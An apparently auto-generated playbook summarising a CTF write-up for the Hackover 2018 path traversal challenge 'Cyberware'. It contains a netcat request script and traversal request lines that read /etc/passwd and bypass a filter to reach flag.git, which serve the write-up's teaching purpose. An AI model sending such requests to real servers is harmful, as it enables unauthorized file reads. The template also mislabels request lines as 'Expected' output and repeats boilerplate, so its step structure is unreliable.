# Cyberware (web, 416, 24 solved)

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-76521E11AAC593AD`
> Repository: p4-team/ctf
> Original path: 2018-10-06-hackover/web_cyberware/README.md
> Source: https://github.com/p4-team/ctf/blob/d7862e2c995fb04599a71f601d3fdababf52934b/2018-10-06-hackover/web_cyberware/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `path_traversal`
**Platform:** 2018 10 06 Hackover
**Difficulty:** 

## Description

Public 2018 10 06 hackover write-up for Cyberware (web, 416, 24 solved).

## Concept

Public 2018 10 06 hackover write-up for Cyberware (web, 416, 24 solved).

## Objective

Reproduce the documented solution for Cyberware (web, 416, 24 solved) and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Documented command 1
- Documented command 2
- Documented command 3
- Documented command 4

## Tools

netcat, python, file, git, dig

## Phases

### analysis: Documented command 1

Run the documented command 1 and inspect its output.

```python
from crypto_commons.netcat.netcat_commons import nc

def main():
    s = nc("cyberware.ctf.hackover.de", 1337)
    s.sendall("GET /fox.txt  HTTP/1.0\r\nConnection: close\r\n\r\n")
    print(s.recv(9999))
    print(s.recv(9999))
    pass

main()
```

### exploitation: Documented command 2

Run the documented command 2 and inspect its output.

**Expected:** HTTP/1.1 200 Yippie
Server: Linux/cyber
Date: Sun, 07 Oct 2018 14:50:19 GMT
Content-type: text/cyber
Content-length: 414

### exploitation: Documented command 3

Run the documented command 3 and inspect its output.

**Expected:** s.sendall("GET ./etc/passwd  HTTP/1.0\r\nConnection: close\r\n\r\n")

### exploitation: Documented command 4

Run the documented command 4 and inspect its output.

```python
if path.startswith('flag.git') or search('\\w+/flag.git', path):
            self.send_response(403, 'U NO POWER')
            self.send_header('Content-type', 'text/cyber')
            self.end_headers()
            self.wfile.write(b"Protected by Cyberware 10.1")
            return
```

### exploitation: Documented command 5

Run the documented command 5 and inspect its output.

**Expected:** s.sendall("GET ./home/ctf//flag.git  HTTP/1.0\r\nConnection: close\r\n\r\n")

## Source

- Repository: `p4-team/ctf`
- Path: `2018-10-06-hackover/web_cyberware/README.md`
- Commit: `d7862e2c995fb04599a71f601d3fdababf52934b`
- URL: https://github.com/p4-team/ctf/blob/d7862e2c995fb04599a71f601d3fdababf52934b/2018-10-06-hackover/web_cyberware/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
